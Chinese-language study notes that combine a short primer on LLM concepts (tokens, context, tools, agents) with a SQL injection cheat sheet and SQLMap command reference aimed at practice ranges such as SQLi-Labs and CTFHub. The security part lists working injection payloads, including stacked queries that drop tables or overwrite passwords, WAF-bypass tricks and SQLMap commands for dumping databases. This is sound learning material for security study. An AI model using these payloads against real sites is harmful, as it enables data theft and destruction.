# AI 基础概念笔记

## 1. LLM (大语言模型)
- **原理**：依据用户语句，通过预测词语逐渐补全回答（为什么大模型要一个词一个词输出答案）。

## 2. Token (词元)
- **原理**：大模型本质是数学函数，不认识人类文字。Tokenizer 通过编码进行文字-数字转换，首先把用户问题切成一个个小片段 token，再把每个 token 映射为数字 token id，后由大模型接收并给出回答内容的 tokenid，再由 tokenizer 翻译为 token。

## 3. Context (上下文)
- **原理**：一段对话内追加问题时，本质上程序会把整段对话历史一起发过去，大模型会一起分析，类似记忆功能。
- **Context Window**：上下文窗口是 context 能容纳的最大 token 数量；RAG 可以抽取问题中最匹配的几个片段交给 LLM 处理。

## 4. Prompt (提示词)
- **原理**：即语句。
- **User Prompt**：用户输入。
- **System Prompt**：后台配置。

## 5. Tool 与 Agent
- **Tool (外部函数)**：用户提问 -> 消息发给平台 -> 平台给大模型消息和对应工具 -> 大模型向平台调用工具指令 -> 平台调用此工具拿到信息 -> 返回给大模型 -> 大模型再用人类文字给平台信息 -> 平台再给用户结果。
- **MCP**：工具接入平台的统一规范（模型上下文协议）。
- **Agent**：自主调用工具能力。
- **Agent Skill**：预先指令。

## 大语言模型处理流程
大模型本质是数学函数，不认识人类文字。Tokenizer 通过编码进行文字-数字转换，首先把用户问题切成一个个小片段 token，再把每个 token 映射为数字 token id，后由大模型接收。通过自注意力找 token 关系，从而进行预测词语，再给出回答内容的 tokenid，再由 tokenizer 翻译为 token。
# 网络安全：SQL 注入基础与公式笔记

> 知识体系构建与常用注入类型公式梳理。

## 📌 0. 前置核心概念
在学习具体类型前，必须牢记两个关键符号：
*   **单引号 `'`**：用于闭合原 SQL 语句中的字符串。
*   **注释符**：用于注释掉原 SQL 语句中剩余的部分。
    *   `-- ` （注意：MySQL中 `--` 后面通常需要跟一个空格，或者使用 `--+`）
    *   `#` （常用于 URL 中，浏览器会自动 URL 编码为 `%23`）
    *   `/**/` （内联注释，常用于绕过空格过滤）

---

## 🛡️ 1. 必学注入类型与公式

### ① 联合注入 (Union-Based)
**原理**：利用 `UNION` 操作符将恶意查询的结果拼接到原查询结果中并回显在页面上。
**前提**：页面有回显位，且必须知道原查询的**列数**。

**公式**：
1.  **判断列数**：
    *   `?id=1' ORDER BY 3 --+` （递增数字直到报错，报错前一个数字即为列数）
    *   `?id=1' UNION SELECT 1,2,3 --+` （看页面回显哪几个数字，数字就是回显位）
2.  **获取数据**：
    *   `?id=-1' UNION SELECT 1, database(), user() --+` （`-1` 是为了让前面的查询报错为空，从而只显示后面的结果）
    *   `?id=-1' UNION SELECT 1, group_concat(table_name), 3 FROM information_schema.tables WHERE table_schema=database() --+` （查表名）

### ② 报错注入 (Error-Based)
**原理**：利用数据库的某些函数（如 `updatexml`, `extractvalue`）在执行时故意产生错误，并将查询结果包含在错误信息中返回给前端。
**前提**：页面会显示 SQL 报错信息。

**公式**：
*   `?id=1' AND updatexml(1, concat(0x7e, (SELECT database()), 0x7e), 1) --+`
    *(注：`0x7e` 是 `~` 的十六进制，用于包裹报错信息方便提取；`concat` 用于拼接)*
*   `?id=1' AND extractvalue(1, concat(0x7e, (SELECT user()), 0x7e)) --+`

### ③ 时间盲注 (Time-Based Blind)
**原理**：页面既不回显数据也不报错。通过构造特定的 SQL 语句，如果条件成立，就让数据库延迟响应，通过页面加载时间来判断数据是否正确。

**公式**：
*   **判断注入点**：`?id=1' AND sleep(5) --+` （如果页面卡了5秒，说明存在注入）
*   **提取数据**：`?id=1' AND if(substr(database(),1,1)='s', sleep(5), 0) --+` （如果数据库名第一位是 's'，则延迟 5 秒）

### ④ 布尔盲注 (Boolean-Based Blind)
**原理**：页面不回显数据也不报错，但条件成立（True）和条件不成立（False）时，页面的显示状态（如显示“登录成功” vs “登录失败”）会有所不同。

**公式**：
*   `?id=1' AND length(database())>5 --+` （如果页面正常显示，说明数据库名长度大于5）
*   `?id=1' AND substr(database(),1,1)='a' --+` （如果页面正常，说明第一位是 'a'）

### ⑤ HTTP头注入
**原理**：某些代码会将 HTTP 请求头（如 `User-Agent`, `Referer`, `X-Forwarded-For`）的内容记录到数据库，如果未过滤，也会产生注入。

**公式**：直接在 Burp Suite 中拦截请求，将注入语句（如 `' OR sleep(5) #`）替换到 HTTP 请求头对应的字段中。

### ⑥ 堆叠注入 (Stacked Queries)
**原理**：利用分号 `;` 结束上一条语句，并执行下一条恶意 SQL 语句。
**前提**：数据库驱动支持多语句执行（如 PHP 的 `mysqli_multi_query`）。

**公式**：
*   `?id=1'; UPDATE users SET password='123' WHERE id=1 --+`
*   `?id=1'; DROP TABLE users --+`

### ⑦ 宽字节注入 (Wide Byte)
**原理**：当代码使用 `addslashes()` 转义单引号变成 `\'` 时，如果数据库使用了 GBK 编码，可以构造 `%df%27`。`%df` 会与转义符 `%5c` 结合成汉字，从而吃掉反斜杠，让单引号逃逸闭合。
**前提**：数据库编码为 GBK 等宽字节。

**公式**：
*   `?id=1%df' UNION SELECT 1,2,3 --+` （在 URL 中发送）

### ⑧ 二次注入 (Second-Order)
**原理**：恶意代码第一次存入数据库时被转义了，但当网页第二次从数据库读取该数据，并再次拼接到 SQL 语句执行时，导致注入爆发。
**场景**：注册账号时输入恶意字符 -> 修改密码时触发。

---

## 🚀 2. 进阶：WAF 绕过手法
当过滤了等号、空格时怎么办？

*   **绕过空格**：
    *   用注释代替：`?id=1'/**/UNION/**/SELECT/**/1,2,3--+`
    *   用括号：`?id=1'AND(SELECT(database()))--+`
    *   用换行符 `%0a` 或制表符 `%09`。
*   **绕过等号 `=`**：
    *   用 `LIKE`：`substr(database(),1,1) LIKE 'a'`
    *   用 `IN`：`substr(database(),1,1) IN ('a')`
    *   用大于小于号：`substr(database(),1,1) > 'a'`

---

## 🎯 3. 实战靶场与工具推荐

*   **靶场**：
    *   **CTFHub** (覆盖所有类型)
    *   **SQLi-Labs** (重点练习：`Less-28` 过滤绕过、`Less-38` 堆叠注入)
*   **工具**：
    *   手注训练
    *   **buuctf** (在线环境)
    *   **SQLMap** (掌握基础用法)
    *   **Python** (编写常见盲注脚本)
# AI 基础概念与 Web 安全实战笔记

> 本篇笔记结合了 AI 基础概念整理，以及 SQL 注入知识体系梳理与 SQLMap 工具实战命令速查。

## 1. LLM (大语言模型)
*   **原理**：依据用户语句，通过预测词语逐渐补全回答（为什么大模型要一个词一个词输出答案）。

## 2. Token (词元)
*   **原理**：大模型本质是数学函数，不认识人类文字。Tokenizer 通过编码进行文字-数字转换，首先把用户问题切成一个个小片段 token，再把每个 token 映射为数字 token id，后由大模型接收并给出回答内容的 tokenid，再由 tokenizer 翻译为 token。

---

# Web 安全：SQL 注入与 SQLMap 实战笔记

SQLMap 的 `--technique` 参数决定了它将尝试哪种注入技术。默认会按 `BEUSTQ` 的顺序进行测试，你可以通过指定字母来**强制或限制**测试的类型，这对新手很有帮助，能让工具专注于你正在练习的特定漏洞。

## 1. 各注入类型的 SQLMap 写法

| 注入类型 (图中列举) | 对应 `--technique` 参数 | 实战命令示例 (以 `http://target.com/?id=1` 为例) |
| :--- | :--- | :--- |
| **联合注入** (UNION) | `U` | `sqlmap -u "http://target.com/?id=1" --technique=U --batch` |
| **报错注入** (Error-based) | `E` | `sqlmap -u "http://target.com/?id=1" --technique=E --batch` |
| **布尔盲注** (Boolean) | `B` | `sqlmap -u "http://target.com/?id=1" --technique=B --batch` |
| **时间盲注** (Time-based) | `T` | `sqlmap -u "http://target.com/?id=1" --technique=T --time-sec=5 --batch` |
| **堆叠注入** (Stacked) | `S` | `sqlmap -u "http://target.com/?id=1" --technique=S --batch` |
| **宽字节注入** | 需结合 `--tamper` | `sqlmap -u "http://target.com/?id=1" --tamper=unmagicquotes --charset=GBK --batch` |
| **二次注入** | 使用 `--second-order` | `sqlmap -r request.txt --second-order="http://target.com/profile" --batch` |
| **HTTP头注入** | 需提升 `--level` | `sqlmap -u "http://target.com/" --level=3 --batch` (会测试User-Agent/Referer) |

> **笔记要点**：
> *   `--time-sec`：在时间盲注时，可以自定义延迟秒数，方便观察响应。
> *   **宽字节注入**：本质是绕过转义，因此依赖 `--tamper` 脚本和 `--charset` 参数。
> *   **二次注入**：需要一个请求文件 (`-r`)，并指定数据最终会被再次读取的页面 (`--second-order`)。

## 2. SQLMap 常用命令速查

这是从基础检测到数据提取的完整流程，建议作为日常操作的“主干道”来记忆。

### 基础检测与目标指定
*   `-u "<URL>"`：指定目标URL（GET请求）。
*   `-r <request.txt>`：从文件加载完整的HTTP请求（适合处理POST、Cookie、复杂头信息）。
*   `--data="<POST_DATA>"`：指定POST请求体数据。
*   `--batch`：**推荐新手必加**，自动选择默认选项，避免扫描过程中被询问。

### 信息获取与数据枚举
*   `--dbs`：列出所有数据库。
*   `-D <DB> --tables`：列出指定数据库中的表。
*   `-D <DB> -T <TABLE> --columns`：列出指定表中的列。
*   `-D <DB> -T <TABLE> -C <COLUMNS> --dump`：导出指定列的数据。
*   `--current-db` / `--current-user`：获取当前数据库和用户。

### 性能与规避
*   `--level=<1-5>`：测试等级。级别越高，检测越全面（例如会测试Cookie、User-Agent等头注入），新手建议从1或3开始。
*   `--risk=<1-3>`：风险等级。越高越可能产生侵入性操作，默认1即可。
*   `--tamper=<script>`：使用脚本绕过WAF/过滤（如 `space2comment`，用于图中“绕过空格”的进阶练习）。
*   `--proxy="http://127.0.0.1:8080"`：设置代理，方便用Burp Suite观察流量。

## 3. 进阶技巧：绕过与脚本

你图中提到的“禁用等号/空格”等绕过，在SQLMap里通常依靠 `--tamper` 和 `--technique` 的组合。

*   **绕过空格**：`--tamper=space2comment`（用`/**/`替代空格）。
*   **绕过等号**：可以使用 `like`、`regexp` 或 `between` 的注入载荷，通过 `--tamper` 脚本自动处理，或指定 `--technique` 让工具生成不依赖等号的语句。
*   **Python脚本**：如果你想学习编写盲注脚本，可以先利用 `--technique=T` 确认时间盲注存在，然后分析SQLMap的 `--time-sec` 机制，自己用 `requests` 库构造 `IF(...,SLEEP(5),0)` 的请求来判断字符。

## 4. 新手避坑指南

*   **目标参数要明确**：尽量用 `-p` 指定要测试的参数（如 `-p id`），避免SQLMap测试无关参数浪费时间和触发WAF。
*   **目标文件 (`-r`) vs 直接URL (`-u`)**：当目标需要登录（Cookie）或有复杂请求头时，务必用Burp Suite抓包保存为文件，使用 `-r` 来1:1模拟浏览器请求，这比手动拼 `--cookie` 更可靠。
*   **CTFHub/BUU/Burp**：你截图里提到的靶场，练习时多利用 `--flush-session` 清空缓存重试，或 `--level=3` 来测试更隐蔽的注入点。
